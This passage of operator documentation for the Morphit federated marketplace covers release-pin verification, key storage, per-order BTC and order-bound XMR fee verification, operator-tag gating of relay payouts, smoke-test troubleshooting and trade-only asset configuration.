  every node refuses the order alike. A node that does not check the method
  (its address line set empty, or no explorer answers) still stores the
  order, but keeps it pending, never promotes it by attestation, and does
  not show it on its own pages; nodes that do check settle it.
- **Featured slot:** 50 BLURT per hour on every node.
  `MORPHIT_INDEXER_FEATURE_FEE_BLURT_PER_HOUR` only counts for older bids.
- **Who may be paid the 90% leg** (listing fees, featured bids and first
  messages to strangers): any operator's fees account registered on chain
  in a block before the payment's, on every node. Your own
  `MORPHIT_INDEXER_FEE_RECIPIENT` setting no longer counts by itself, not
  even on your own node. So **register it**: while your indexer sees that it
  is not in your on-chain registration, your site tells its users to pay
  their whole fee to the Morphit treasury instead (one transfer, accepted
  everywhere) until you run, on your server, `sudo morphit-ops register`.
  To check, on your server: `sudo morphit-ops status`, section **Fees
  account (federation)**: the line **BLURT fees go to:** must not say
  "not registered on chain" (before 1 November) or "the Morphit treasury,
  until your fees account … is registered on chain" (from then).
- **Switched-off assets and payment methods**
  (`MORPHIT_INDEXER_DISABLED_ASSETS`, `MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS`):
  such orders are stored like on every other node and only hidden from your
  own pages (orderbook, live stream, feeds, the featured strip, order pages
  and lists). Before, your node refused them, so its records differed from
  its peers'.
- **Fee attestation** (BTC/XMR orders an explorer cannot settle): the
  quorum is counted the same way on every node, and the phase is `'launch'`
  on every node (§20).

An instance that applies blocks from that time with an older release
stores other verdicts than its peers, so **every instance must run
v1.21.18 or later before then.**

### 40.8 Verifying federation propagation

Within a few minutes of broadcasting a release op,
every federated indexer should reflect the new pin in
its `/v1/release` response.  Verify by polling:

```
# Canonical
curl https://morphit.io/v1/release | jq .treasury

# Community operators (from /v1/instances list)
for instance in alice.example.com bob.example.org; do
    echo "== $instance =="
    curl -sS "https://$instance/v1/release" | jq .treasury
done
```

Each response should show the **same** `treasury`
object you broadcast.  Specifically, every response's
`treasury.xmr` should have **only `address` and
`piconero` fields** — no `viewkey` (an
invariant; the response is passed through `stripViewkey`
on output as defense-in-depth).

### 40.9 Rotating the addresses later

To rotate the BTC or XMR address (e.g., new wallet),
broadcast a **new** `morphit_release_v1` op with
updated treasury fields.  The indexer's `/v1/release`
query returns "the most recent valid release," so the
new op supersedes the previous one within ~3 seconds.

**Don't rotate frequently.**

- BTC: rarely (every few years, if at all).
- XMR address: as needed.  Pre-Part-108++, XMR
  rotation also required a coordinated env-update.
  Now it's just the chain-pin update.  No more env
  coordination overhead.

If you do rotate, **announce it on the Matrix channel
`#agorise:matrix.org` and the canonical Morphit Blurt
account's blog before broadcasting**, so users in
flight can wait out the transition.

### 40.10 The keys reference table

| Key | Account | Where it lives | Used for | Frequency |
|---|---|---|---|---|
| Posting | `@morphit` | YOUR personal laptop, OFF the morphit.io server | Release ops (incl. treasury chain-pin) | Rare (4-12/year) |
| Active | `@morphit-relay` | The file `MORPHIT_RELAY_ACTIVE_KEY_FILE` names (`/etc/morphit/relay.keystore` on a guided/Ansible install), mode 0600, encrypted envelope | Account creation, operator payouts, all relay broadcasts | Constant (hundreds/day at scale) |
| Owner (both accounts) | `@morphit` and `@morphit-relay` | Paper, in a safe, off any networked machine | Active-key rotation, posting-key rotation | Almost never |
| **XMR private view key** | **morphit-treasury wallet** | **NOT REQUIRED on operator box (later+; env var removed).**  Stays in your wallet's seed/keystore for personal access only. | None — diagnostic script retired. | **Generated once, never read by indexer code, never on chain, never in any API.** |
| Posting (per-user, syndication) | Each individual user | User's own keychain / in-page WIF unlock | Their own syndication posts | Per-user |
| **XMR tx key** | **The user, per payment** | User's own wallet (CLI `get_tx_key` / GUI / Feather / Cake / Monerujo) | Proving THIS fee payment (and, once bound, its order) | Per-payment, public in the order op |
| XMR treasury main address (`primary_address`) | The maintainer | Treasury wallet, `address` #0 | Order-bound XMR fees (§40.13) | Public, chain-pinned |
| BTC treasury account public key (`xpub`) | The maintainer | Sparrow "Morphit BTC fees" wallet (zpub) | Per-order BTC fee addresses (§40.12) | Public, chain-pinned |

The treasury chain-pin specifically uses the
`@morphit` posting key — the key you keep off the
production server.

The later+ design eliminates the operator's role
in holding any XMR-specific secret on the production
box.  The only verification input is the user's
per-payment tx key, published with the order (§40.13).

### 40.11 Migration path

If you're upgrading from a deployment:

1. **Pull and deploy** the release.  Your
   `MORPHIT_INDEXER_XMR_FEE_VIEWKEY` env var line (if
   present) is harmless — zod ignores unknown env vars,
   so the line is silently dropped.  You can delete the
   line from `/etc/morphit/indexer.env` next time you
   touch the file.
2. **Restart the indexer.**  It will start using
   `MoneroProofFeeVerifier` (per-payment proofs) instead
   of the deleted `MoneroExplorerFeeVerifier` (view-key
   decryption).
3. **No coordinated migration with users.**  Pre-Part-
   108++ XMR orders that submitted only a txid will be
   rejected by the new structural validator with reason
   `tx_proof_required_for_xmr` — but pre-launch, there
   are zero such orders, so this is a no-op.
4. **You can safely remove your view key from env**
   once you're confident the new path works.  Or leave
   it; it's ignored.
5. **Optional:** if you want priority #2 maximum
   independence, set up a self-hosted Monero block
   explorer (§40.4 option 2) and switch
   `MORPHIT_INDEXER_XMR_EXPLORER_URLS` to point at it.

Pre-launch (zero live instances), there's no user-
impact migration concern.  Post-launch, the same
upgrade path would require coordinating with users
about the new tx_proof requirement — but that
coordination simply doesn't apply yet.

(v1.20.0: the `tx_proof` input described here never verified against
the explorers. XMR orders now carry `tx_key` and are refused without it
as `tx_key_required_for_xmr`; OutProof-only orders are
`proof_unsupported`. See §40.13.)

### 40.12 Per-order BTC fee addresses (v1.20.0, MK-H2)

**Why.** Until v1.20.0 a BTC listing fee was a payment to ONE treasury address,
claimed by pasting its txid into the order op. Anyone watching that address
could paste a victim's txid into their own order first (v1.18.0 only made the
victim's order say `reused`). Now the release op can pin the treasury wallet's
BIP84 *account* public key (`treasury.btc.xpub`). From the block after that
release, every BTC-fee order gets its own address — receive address *n* of that
key — and a payment to it can only ever verify that one order. The user posts
first (no txid), then sees the address, the exact amount and a `bitcoin:` QR
code; the indexers watch the address and put the order on the orderbook once
the payment has 1 confirmation.

**How n is chosen.** n counts the earlier BTC-fee order ops without a txid under
the same key, in chain order, taken from the `ops` event log (every indexer,
every version, stores every op there), so every indexer computes the same n.
Rules (frozen): at most 3 such orders per account per 24 h of block time, and a
reused permlink gets no address. The browser re-derives address n itself from
the chain-verified release op and shows it only if it matches its indexer.

**Where things live.** Derivation: `packages/release-schema/src/btcXpub.ts`
(shared by validator, indexer and browser). Numbering:
`apps/indexer/src/indexer/fee/btcFeeAddressIndex.ts` (table
`btc_fee_address_log`, a rebuildable cache; migration v65). Watching:
`externalFeeRecheck.ts` (every 30 min for 7 days after posting, then once a day
up to 90 days). UI: `BtcFeePayPanel.svelte` (post success card + My orders).

**What the maintainer does (all on the LAPTOP unless it says server):**

1. Make a wallet used ONLY for Morphit BTC fees (Sparrow, laptop):
   File → New Wallet → name it "Morphit BTC fees" → Create Wallet. Leave
   Policy Type = Single Signature and Script Type = Native Segwit (P2WPKH).
   Click "New or Imported Software Wallet" → Generate New → write the words
   down → Confirm Backup… → Create Keystore → Import Keystore → Apply (set a
   password). Never receive anything else in this wallet: its public key
   will be on the blockchain, so everyone can see every address of it.
   A new HD account in a phone wallet works the same way (Mycelium: add a new
   HD account and copy its zpub), as long as it is a NEW account that has
   never received anything — not the account holding the shared treasury
   address (v1.20.2: step 3 refuses a used one).
2. Copy its public key (Sparrow, laptop): Settings tab → Keystores → right-click
   the long key in the "xpub / zpub:" field → **Copy zpub**. (Never the seed
   words, never anything starting with xprv/zprv.)
3. Save it into the repo (laptop, repo root):
   ```
   npx tsx apps/indexer/scripts/set-treasury-btc-xpub.ts 'PASTE-THE-ZPUB-HERE'
   ```
   It refuses private, testnet, nested-segwit and non-account keys and changes
   nothing then. It prints addresses #0, #1, #2 — they must be the first three
   rows of Sparrow's Addresses tab (Receive Addresses table; Mycelium shows
   only the next unused one, which on a new account is #0). If not:
   `git checkout apps/indexer/src/config/canonicalTreasury.ts` and start again.

   **v1.20.2 — it refuses an account that was ever used.** Before saving, it
   asks blockstream.info and mempool.space (the indexers' clearnet fallback explorers) about
   receive #0–#19 and saves only if none has any transaction, confirmed or
   pending. Why: order n is paid when address n has *ever* received the fee
   (`chain_stats.funded_txo_sum`), so an address that already received coins
   would make its order look paid. A used account is refused with the first
   used address named; make a new account and run it again. If no explorer
   answers it saves nothing and says so; `--explorer <Esplora base URL>` picks
   another one, and `--skip-history-check` saves without asking (only for an
   account you know is brand new). Re-running with the key already saved
   changes nothing and asks no explorer. Prefix `torsocks` if the laptop's IP
   should not be seen asking about these addresses.
4. Ship it in the FIRST release AFTER v1.20.0 is running on all three boxes
   (morphit.io, morphitir, morphitlat) — an older frontend still asks users
   to pay the shared address first and paste the txid, which v1.20.0 indexers
   refuse after the pin. The normal ELI5 ceremony does the rest: Block 3's
   `release-build-payload.ts` reads the key from `canonicalTreasury.ts`, pins
   it next to the old address, and prints addresses #0-#2 again — compare them
   with Sparrow once more before Block 4 broadcasts.
5. Keep the wallet seeing every payment (server, as root, any time):
   ```
   sudo morphit-ops treasury btc
   ```
   It prints the key id, how many addresses were handed out, the longest run
   of unused ones, and the gap limit to set: Sparrow → the fee wallet →
   Settings → Advanced… → Gap limit. Add `--addresses` for the full list.
6. When you move the fees out, send the WHOLE balance ("Max") to your main
   wallet, so no change stays in the fee wallet (its change addresses are
   public too, because the key is).

The old shared address stays in every release op (older software needs it, and
BTC orders posted before the pin are still verified against it) — keep
watching it in its old wallet.

**Upgrading a node that saw the pin release while on v1.19 (V3-1).** The
ceremony order means morphitir and morphitlat index the v1.20.0 release op
while still running v1.19. v1.19 stores that release's treasury WITHOUT
`btc.xpub` / `xmr.primary_address`, and rejects the BTC orders without a txid
and the XMR orders with a tx key posted before it upgrades. Nothing to do by
hand: at every boot, before applying a block, a v1.20 indexer re-validates
every stored release from the raw op in its event log and replays the order
ops an older version refused for reasons the current one no longer gives (and
the cancels/replaces of those orders), in chain order
(`apps/indexer/src/indexer/reconcileUpgrade.ts`). Its logs say
`upgrade_release_rows_backfilled` / `upgrade_rejections_reapplied` when it did
something. After that the node numbers and binds exactly like the others
(proven against a node that indexed the same blocks on v1.20).

**The re-pin tool reads the chain, not the node (V3-1).** On the maintainer's laptop,
`treasury-repin-broadcast.ts --node <indexer>` now takes only WHICH release op
is current from `/v1/release`, reads that op from its block via two RPC
endpoints that must agree (`--rpc <url>` to choose them), and REFUSES (exit 1,
nothing built) if the node's served treasury differs — naming the missing
fields, e.g. `treasury.btc.xpub` on a node that has not upgraded. The next op
keeps every field of the chain op (`distribution`, `federation`, …) and only
re-prices the treasury amounts.

**Watching addresses (V3-3).** Address checks have their own budget (40 per
10-minute pass), separate from txid re-checks. A new order's address is
checked on the next pass; an address with money seen (confirmed or in the
mempool) every pass; an address with nothing seen after half the order's age
at the last look, between 5 minutes and 12 hours (24 hours after 7 days); up
to 90 days. The payer's panel has an "I've paid — check now" button:
`POST /v1/orders/<account>/<permlink>/check-fee`, at most once per order per
minute and 30 per minute per instance (plus the usual per-client limit).

**Cross-check with other instances (V3-5, V3-6).** Before showing a fee
address, the pay panel asks its own indexer to ask up to two directory peers
which address THEY gave the order (`GET …/btc-fee-crosscheck`; peers answer
`GET …/btc-fee`). If any peer disagrees, no address is shown and the payer is
told calmly to try later or use another instance. If no peer answers (a
hidden-only node with no hidden peers, or all peers down), the address is shown
from this node alone. The browser also asks for no more than the chain-pinned
`treasury.btc.satoshis`, whatever the indexer says, and after a key rotation
derives an older order's address from that order's own key only if the key is
found in @morphit's release history on chain.

**Forged blocks (V3-6).** A block holding a per-order-address BTC order op
(after an xpub pin) or any release op is applied only when two RPC
operators serve the same transactions at those positions; otherwise the
block is fetched again (log `block_not_confirmed`, and
`fee_relevant_block_forged` when two operators agree on different content).
Counting only ops whose signature verifies was considered and rejected: an
attacker can sign an op with their own key and never broadcast it — the
signature verifies, the op was never on chain. **Residual risk, stated:** a
node whose RPC pool has fewer than two operators applies such blocks
single-source (log `fee_relevant_block_single_source`); a pair of operators
that never agree is given up on after 5 tries (log
`fee_relevant_block_unconfirmed_applied`, an error); a block with a real op
WITHHELD is not detected here; and the browser's cross-check comes from the
payer's own indexer, so it protects against an honest node with a divergent
log, not against a lying operator — who, bound by the browser's own
derivation from the chain-pinned key and amount, can at worst point at
another treasury address. Operators: keep at least two RPC operators in the
pool. Operators are counted by the names in the node list; the default hidden-network nodes are run by the project, so on a hidden-only node this agreement is not between independent parties.

### 40.13 XMR fees: the transaction key, and order-bound payments (v1.20.0, M-X1 + MK-H2)

**What changed for every XMR fee (M-X1, live as soon as v1.20.0 runs).** Until
v1.20.0 the order op carried a wallet "payment proof" (`OutProof…` from
`get_tx_proof`) and the indexer sent it to the explorers as `viewkey=` with
`txprove=1`. The explorers cannot use it: `onion-monero-blockchain-explorer`
parses that parameter as a 64-hex **transaction private key** and nothing else
(`src/page.h` `json_outputs` → `parse_str_secret_key`), so every XMR order ended
`missing`. Since v1.20.0 the order op carries `tx_key` — the payment's
transaction key, 64 hex, from the payer's wallet (`get_tx_key <txid>` in
monero-wallet-cli; "Transaction key" in the GUI's transaction details;
"Copy Tx Secret Key" in Feather; "Transaction Key" in Cake Wallet; "TX Key" in
Monerujo). Orders that still carry only an OutProof are stored
`proof_unsupported` — never sent to an explorer, never re-checked — and the
v65 upgrade marks already-stored ones the same way (their txid is released so
the payer can post again with the tx key). Posting with neither is refused
(`tx_key_required_for_xmr`).

**Privacy of the tx key.** The key goes on chain in the order op. It proves
the fee output to anyone, and it cannot spend. It is more revealing than an
OutProof in one way: someone who ALSO knows the payer's own wallet address can
use it to find the change output of that fee payment (and its amount). The post
page says so and advises paying the fee from an address the payer has not
shared (or paying in BLURT).

**Order-bound XMR fees (MK-H2) — off until the maintainer pins the main address.** Once a
release op carries `treasury.xmr.primary_address` (the treasury wallet's MAIN
address, `4…`), from the next block on an XMR fee must be paid to the
INTEGRATED address of that main address carrying the order's payment ID,
`Keccak-256("morphit-fee-v1|" + account + "/" + permlink)[0..8]`. Each indexer
proves the amount with the tx key at the main address (`/api/outputs?txprove=1`)
and decrypts the transaction's encrypted payment ID (`/api/transaction/<txid>`
→ `payment_id8`, checked against the raw `extra`) with the same key:
`pid XOR Keccak(8·r·A ‖ 0x8d)[0..8]`. Only the order whose payment ID it
carries can be paid by a transaction, so a txid + key copied from someone's op
pays for nothing (the copier's order is `missing`) and cannot knock the payer
out as `reused`; the first-claim-wins rule is not applied to bound orders, and
attestations never promote them. The browser picks the listing's permlink
BEFORE the payment (kept in the draft) and shows the integrated address,
computed from the chain-verified release. The pre-pin shared address stays in
every release op; orders posted before the pin are still checked against it.

**Offline verification done (builder M).** Address encoding, integrated
addresses and encrypted-payment-ID vectors were generated with the PyPI
`monero` package and compared byte-for-byte; the tx-extra walk was checked
against its `ExtraParser`; explorer field semantics were read from
`onion-monero-blockchain-explorer` source. What could NOT be checked offline:
that the explorers in `MORPHIT_INDEXER_XMR_EXPLORER_URLS` actually run a
version that answers this way for a real transaction. Hence the checklist.

#### Before pinning — The maintainer's one-time checklist

**Pinning makes the main address public — decide first (v1.20.2 note).** The
`4…` address goes on chain in every later release op, and every integrated
address the post page shows carries it (its spend and view keys are in the
middle of the integrated address). It does NOT reveal the balance, the incoming
payments, or that the published `8…` fee subaddress belongs to the same wallet
(all of those need the private view key). What binding buys is small: without
it, a copied txid + tx key can only beat the payer inside the same block. Not
pinning is a supported choice: XMR fees keep working unbound, as in step 1.
(As of v1.20.2 the treasury's XMR is deliberately NOT pinned.)

The self-test runs from the repo root as written below since v1.20.2 (before,
it stopped with "Cannot find package '$indexer'" unless run from inside
`apps/indexer`). `--account` is
only a label for the test's payment ID — any Blurt account name works; nothing
is sent to Blurt.

All on **the maintainer's laptop**, in the repo root, with the **treasury wallet** open
in `monero-wallet-cli` (the wallet that owns the current XMR fee subaddress)
and a separate small **payer wallet** (any wallet that shows tx keys).
Run the self-test through Tor (`torsocks npx tsx …`) if the laptop's IP should
not be seen asking explorers about a treasury payment.

1. **Unbound path first (what v1.20.0 does before any pin).** From the payer
   wallet, send the XMR fee amount (default 781250000 piconero) to the
   current fee address (`CANONICAL_TREASURY.xmr`), in a payment of its own.
   After 1+ confirmation, `get_tx_key <txid>` in the payer wallet, then:
   `npx tsx apps/indexer/scripts/xmr-fee-selftest.ts --txid <txid> --txkey <key> --unbound <fee address>`
   Must print `✓ PASS`. If it fails only because some explorers do not answer,
   re-run with `--explorer <url>` for each live one and fix
   `MORPHIT_INDEXER_XMR_EXPLORER_URLS` accordingly (all listed explorers must
   agree in the self-test). A `raw-tx+https://…` explorer is checked the same way
   the indexer does (the self-test prints 'content hashes to the txid: yes' and
   'commitments open').
2. **Main address.** In the treasury wallet: `account switch 0`, then
   `address` (no arguments) — it prints one line, index 0, labelled
   "Primary address": copy that address (starts with `4`, 95 characters).
   `address all` should also list the current fee subaddress, proving it is
   the same wallet.
3. `npx tsx apps/indexer/scripts/set-treasury-xmr-primary.ts <4…address>` — it
   refuses a subaddress / integrated / testnet / stagenet address and prints a
   payment ID and an integrated address. In the treasury wallet run
   `integrated_address <that payment id>`: it must print **exactly** that
   address. (If not: `git checkout apps/indexer/src/config/canonicalTreasury.ts`.)
4. **Bound path, real payment.** Pick your own Blurt account and a throwaway
   permlink (e.g. `order-selftest01`):
   `npx tsx apps/indexer/scripts/xmr-fee-selftest.ts --account <you> --permlink order-selftest01 --primary <4…address>`
   prints where to pay. From the payer wallet send the fee amount there, in a
   payment of its own. After 1+ confirmation:
   `npx tsx apps/indexer/scripts/xmr-fee-selftest.ts --txid <txid> --txkey <key> --account <you> --permlink order-selftest01 --primary <4…address>`
   Must print `✓ PASS`: for every explorer `in tx extra: yes`, `decrypts to …
   ✓ this order`, the proven amount equal to what you sent; step 3 `verified`,
   step 4 `rejected — payment_id_mismatch`.
5. In the treasury wallet: `payments <payment id from step 4>` must list that
   payment — the wallet itself decrypted the same payment ID.
6. Only if 1–5 all pass: commit `canonicalTreasury.ts` and broadcast the next
   release op as usual (the builder pins `primary_address`, printing the
   integrated-address check again). If anything fails, do not pin: XMR keeps
   working unbound, as in step 1.

**Timing note.** Once pinned, orders posted through a pre-v1.20 frontend
(OutProof, shared address) can no longer verify, and a payer whose old
OutProof order became `proof_unsupported` can only re-post that same payment
while fees are still unbound. Leave some time between shipping v1.20.0 and
pinning.

**Undo.** A later release op without `primary_address` turns binding off for
orders posted after it; bound orders already stored keep their binding.
(`treasuryRepin` carries the value forward, so it is only dropped on purpose.)

## 41. Federation-cost attribution — only paying for ops served by YOUR instance

**Origin:** (2026-05-10).

### What this section covers

How Morphit's federation guarantees that each
operator's relay pays only for the ops that route
through their own instance — not for ops happening
on every other operator's instance in the
federation.

### The problem (older)

Morphit's federation worked correctly for the
orderbook layer: every indexer in the federation
saw every Morphit op on chain, and every indexer
kept a consistent view of orders, feedback, and
operator-attribution events.

But the **payout** layer had a gap. These payout
categories are paid by the relay (the drainer broadcasts
what is queued in `relay_pending_transfers`):

| Payout | Trigger |
|---|---|
| Account creation chain fee | HTTP endpoint on the relay (`/v1/account/create`) |
| Welcome bonus (20 BLURT) | `morphit_feedback_v1` op on chain with `order_permlink` |
| Low-balance top-up (2 BLURT by default) | Scanner finds user active in last N days, balance below threshold (1.5 BLURT by default) |
| Loyalty milestone BP delegation | Cumulative-BLURT-paid threshold crossed |

(The operator's 90% share of a BLURT fee is not a relay
payout: the user's own fee transaction sends it straight to
the operator's fees account, see §28.)

Account creation was correctly scoped — an HTTP
endpoint on the relay, so only the operator the
user actually hit pays.  The others were not:
each was triggered by an on-chain op that EVERY
indexer in the federation processed independently.
Result: N operators in the federation → N× relay
spend on every payout-triggering op.

### The fix

Use the existing `operator_tag` field on order ops
as the gate.  Each operator's indexer compares the
op's `operator_tag` against the indexer's own
`MORPHIT_INSTANCE_OPERATOR_TAG` env var; only the
operator named on the op queues the payout.  Other
operators see the op, record it for orderbook /
audit / federation-consistent global state, and
skip the payout queue insert.

Why this is robust:
- The operator named by `operator_tag` is the one
  whose frontend built the fee transaction, so its fees
  account received the 90% share directly. The same
  operator's relay pays the consequences (welcome
  bonus, refills, loyalty BP). A spammer attributing
  orders to a victim operator's tag pays the 90% to
  whichever fees account their own fee transaction
  names, so the tag moves none of the fee. It does make
  the victim operator's relay the one that owes that
  order's welcome bonus and loyalty BP, so watch your
  relay's payout volume (§16 low-balance alerts).
- `operator_tag` is already on chain, already
  public.  Zero new on-chain data, zero new privacy
  leak.

### Configuration

`MORPHIT_INSTANCE_OPERATOR_TAG` in
`morphit.config.env`.  Canonical morphit.io uses
`morphit`.  Community operators pick their own
(e.g. `example-community`).

```
# In morphit.config.env:
MORPHIT_INSTANCE_OPERATOR_TAG=morphit
```

Wizard step 18 captures this at `morphit-ops init`
time.  Same step is reachable via
`morphit-ops edit → Operator tag (federation attribution)`
for ongoing maintenance.

### Conservative default

If `MORPHIT_INSTANCE_OPERATOR_TAG` is unset, the
indexer treats every op as "for a different
operator" and queues NO payouts.  The relay does
nothing.  Better to pay nothing than to pay for
ops you can't prove are yours.

A community operator who skips wizard step 18 will
see their indexer running fine (orderbook updates,
chat works, fee verification works) but their
relay queue will be empty.  The fix is to set the
env var and restart the indexer, or re-run
`morphit-ops edit` to pick the section.

### Community-operator onboarding sequence

For a community operator standing up
`example-community.com`:

1. **Pick your operator tag.**  Wizard step 18
   prompts, and now defaults it to your domain
   (e.g. `example-community.com`) — a great choice
   since it's unique and recognizable.  Constraints:
   lowercase letters, digits, dots, underscores,
   hyphens; 1..64 chars.  Cannot equal an
   already-registered operator's tag, and cannot be
   a project-reserved name (`morphit`, `agorise`,
   etc.) — the wizard blocks those up front.  This
   tag is also what's shown publicly: your entry in
   the federated `/instances` directory and on your
   `/about-this-instance` page.  It's permanent once
   registered.
2. **Register on chain.**  On the server, run
   `sudo morphit-ops register`.  It broadcasts
   `morphit_operator_register_v1` from your operator
   account claiming the tag — using
   `MORPHIT_INSTANCE_OPERATOR_TAG` (so the registered
   tag and your earnings tag match by construction).
   First-come-first-served; once claimed, no other
   operator can use it.  Before broadcasting it shows
   the public key your active key derives to; if the
   account can't cover the operation's small BLURT fee
   (Blurt charges a per-op fee from your LIQUID balance —
   it does NOT gate transactions on mana/RC like
   Hive/Steem; see docs/BLURT-CHAIN-MODEL.md) it tells you
   to top up a little liquid BLURT (≈5 BLURT is ample —
   transfer it, do NOT power it up) and lets you retry in
   place — no full re-run.  See the
   morphit_operator_register_v1 handler in
   apps/indexer/src/indexer/handlers for the op shape.
   - **Re-running it updates your registration.** The op is an
     upsert keyed on the signing account: a later
     `sudo morphit-ops register` replaces display name, origin,
     contact URL and alt-network addresses (a field the new op does
     not carry is left as it was; an origin sent empty withdraws it,
     and your directory row with it). Only the tag is immutable — a
     different tag is rejected (`tag_immutable`).
   - A hidden-service origin must be `http://…onion` /
     `http://….b32.i2p` / `http://….loki`: `https://` is refused (the
     network already authenticates and encrypts). An instance
     registered earlier with an https onion is dialled as http by
     peers; re-register it with `http://`. `alt_addresses.i2p_name` /
     `lokinet` must be real host names (letters, digits, hyphens,
     dots).
   - To verify the saved key at any time, on your server:
     `sudo morphit-ops show-key` prints the public key
     it derives to (never the private key) and checks it
     against the account's keys on the chain (through
     this node's own indexer first): ✓ it matches, or ✗
     it does not and which key it is instead, with
     `sudo morphit-ops edit-active-key` as the fix.
3. **Restart the indexer.**  It will pick up the
   new env var and start queueing payouts for ops
   carrying your tag.
4. **Verify with a test order.**  Have a trusted
   contact post an order through your instance,
   pay the BLURT fee, then leave feedback citing
   the order.  The fee transaction itself pays your
   fees account its 90% share; your relay should
   queue the +20 BLURT welcome bonus and any loyalty
   BP delegation.  Check
   `SELECT * FROM relay_pending_transfers WHERE
   recipient = '<that account>'`.

If steps 2-4 yield nothing in the queue, the most
likely cause is steps 1+3 — verify the env var
matches what `morphit_operator_register_v1`
claimed.

### What "served by us" means in practice

An order op carrying `operator_tag: <YOUR-tag>` was
submitted by a user through your instance's
frontend (the frontend writes the tag from your
indexer's `/v1/instance.operator_tag` endpoint).
That op's relay payouts (loyalty BP, welcome bonus
if the user leaves feedback) are your relay's
obligation.

An order op carrying `operator_tag: <other-tag>`
was submitted through another instance.  Your
indexer records it (for federation-consistent
orderbook + audit) but queues nothing.

### What stays consistent across the federation

These are NOT gated by operator tag — every
indexer in the federation keeps the same view:

- `orders` table contents (modulo `operator_tag`
  column, which records which operator served the
  op)
- `feedback` table contents
- `account_loyalty.cumulative_blurt_paid` per user
- `account_loyalty_milestones` rows
- `accounts.first_trade_complete_at` per user
- `operator_attribution_events` per op

Why: these are "what happened on chain" — every
indexer must agree to keep the orderbook and audit
trail consistent.

These ARE gated:

- `relay_pending_transfers` rows (only your
  operator's are queued by your indexer)
- `operator_earnings` rolling totals (only your
  operator's; since v1.21.8 the Operators page no longer reads them —
  it computes every operator's earnings from `fee_payments`, which
  every indexer keeps alike, and each order count from the node's own
  `orders`)

### Tests + smoke

- `apps/indexer/test/indexer/federationScopeGate.test.ts`
  — 11 scenarios covering all 4 gating sites with
  both gate-passes and gate-fails flows.
- `operatorEarnings.attributeBlurtFeeToOperator`
  returns `attributed_other_instance` when the op's
  tag doesn't match — no DB writes at all in that
  branch.
- `loyalty.trackVerifiedBlurtFee` extended with
  `orderOperatorTag` + `instanceOperatorTag` params;
  gates both first-fee welcome BP and milestone
  delegation queue inserts.
- `feedback` handler looks up cited order's
  `operator_tag` from the `orders` table; queues
  welcome bonus only when matched.
- `lowBalanceScanner.selectCandidates` JOINs
  `orders.operator_tag = MY tag` instead of the
  older `EXISTS ops` (which matched
  federation-wide activity).

**Smoke-suite troubleshooting — `ERR_MODULE_NOT_FOUND` on
`@morphit/asset-registry` (or other `@morphit/*` packages).**
If `bash scripts/run-smokes.sh` fails several runners (typically
single digits — the count drifts each release as smokes are added
or refactored — examples that have historically been affected:
`order-handler`, `rss-orderbook`, `rss-orderbook-xml-validate`,
`edit`, `edit-rpc`, `surface-invariant`) all with the same
`ERR_MODULE_NOT_FOUND` error referencing a `@morphit/*` package,
the cause is that `npm install` hasn't been run at the workspace
root yet, so the symlinks under `node_modules/@morphit/*` that
the workspace setup creates don't exist.  Fix:

```bash
cd ~/morphit      # repo root, where the root package.json lives
npm install --no-audit --no-fund
```

Then re-run the smoke suite; the affected runners should pass.
This is NOT a code regression — `@morphit/asset-registry`,
`@morphit/indexer-client`, `@morphit/operator-config`, etc. are
internal packages whose source lives under `packages/`, and the
workspace symlinks under `node_modules/@morphit/*` are what let
`apps/*/src/...` resolve their imports.  Pure environment setup.

**Smoke-suite troubleshooting — "skipped — TEST_DATABASE_URL is not set".**
Two relay smokes (`drainer-no-double-pay`, `relay-adversarial-rpc`) drive a
real PostgreSQL. Without `TEST_DATABASE_URL` they print that skip line and
no `✓ all N` line, and `run-smokes.sh` counts them as failed — on purpose,
so a guard never passes by not running. Point it at any scratch database
the user may create schemas in (each smoke uses its own schema and drops
it), e.g. `TEST_DATABASE_URL=postgres://morphit:morphit@localhost:5433/morphit_a bash scripts/run-smokes.sh`.
CI's smokes and release jobs get one from a `postgres:16` service.


### Migration

Schema migration v30 adds `orders.operator_tag TEXT`
column (nullable) + index `(operator_tag, account,
created_at)`.  Pre-Part-111 rows stay NULL.  Pre-
launch reality (zero live instances) means this
compat is for replay tests only.

### What "rotating to a new operator account" means

If a community operator decides to switch from
`example-community-old` to `example-community-new`,
they must:

1. Register the new tag on chain.
2. Update `MORPHIT_INSTANCE_OPERATOR_TAG` in
   `morphit.config.env` and restart.
3. Update their frontend's `/v1/instance.operator_tag`
   response (the indexer does this automatically
   from the same env var).

Past ops with the old tag continue to credit the
old operator account (relay payouts already queued
before the switch will still broadcast).
Going forward, new ops will carry the new tag and
queue to the new operator's relay.

Currently no automated migration — operators
rotating accounts handle this manually.  Filed in
backlog as a defer until operational evidence
of demand.

---

## Trade-only asset configuration

**Audience:** operators deciding which trade-only assets their
instance accepts, and how transaction-explorer links resolve for
single-network trade-only assets (BCH, LTC, DASH, DOGE, ZEC, ARRR, DCR, SOL, ETH, XRP, ECX, HIVE, STEEM, BTS) and multi-network trade-only assets (USDT, USDC, DAI).

### How to set this (two paths)

**At install time (recommended):** the `morphit-ops init`
wizard, step 13 "Trade-only asset policy", walks
through every shipped trade-only asset and asks per-ticker
whether to enable it.  Default for each is YES.
The wizard emits the right
`MORPHIT_INDEXER_DISABLED_ASSETS=` line into
`morphit.config.env` — no manual env-file editing needed.

**Post-deploy on a running instance, in your browser:**
visit `/admin/setup-wizard` on your domain.  Toggle the asset
checkboxes (BTC/XMR/BLURT are locked enabled — core federation
assets), hit Copy, paste the emitted line into
`/opt/morphit/morphit.config.env`, and restart the indexer
(`sudo systemctl restart morphit-indexer`).  Read-only page — never
mutates your server, no auth-gating needed.

**Post-deploy or on an existing instance:** edit
`MORPHIT_INDEXER_DISABLED_ASSETS` (and
`MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS`) directly in
`/opt/morphit/morphit.config.env` — both are on the
config allowlist — and run `sudo systemctl restart
morphit-indexer`. An older install may still carry them in
`/opt/morphit/morphit.env`; that is still read, so keep the key
in one file only — move it to `morphit.config.env`.
Browsers see the change at most 5 minutes after restart (the
`/v1/instance` response carries a 5-minute `Cache-Control`
header).

All three paths write the same env var — the CLI wizard, the
browser wizard, and direct env-file editing differ only in
ergonomics.  Re-running any path overwrites the previous
value; there is no merge logic.

### Disabling specific assets instance-wide

**`MORPHIT_INDEXER_DISABLED_ASSETS`** — comma-separated list of
uppercase tickers from the canonical asset registry.  Default empty
(every canonical-registry asset is enabled).  **From 2026-11-01
00:00 UTC (by the order's block time; v1.21.18) a disabled asset is
hidden, not refused:** its orders are stored like on every other
instance and hidden from this instance's pages (orderbook, live
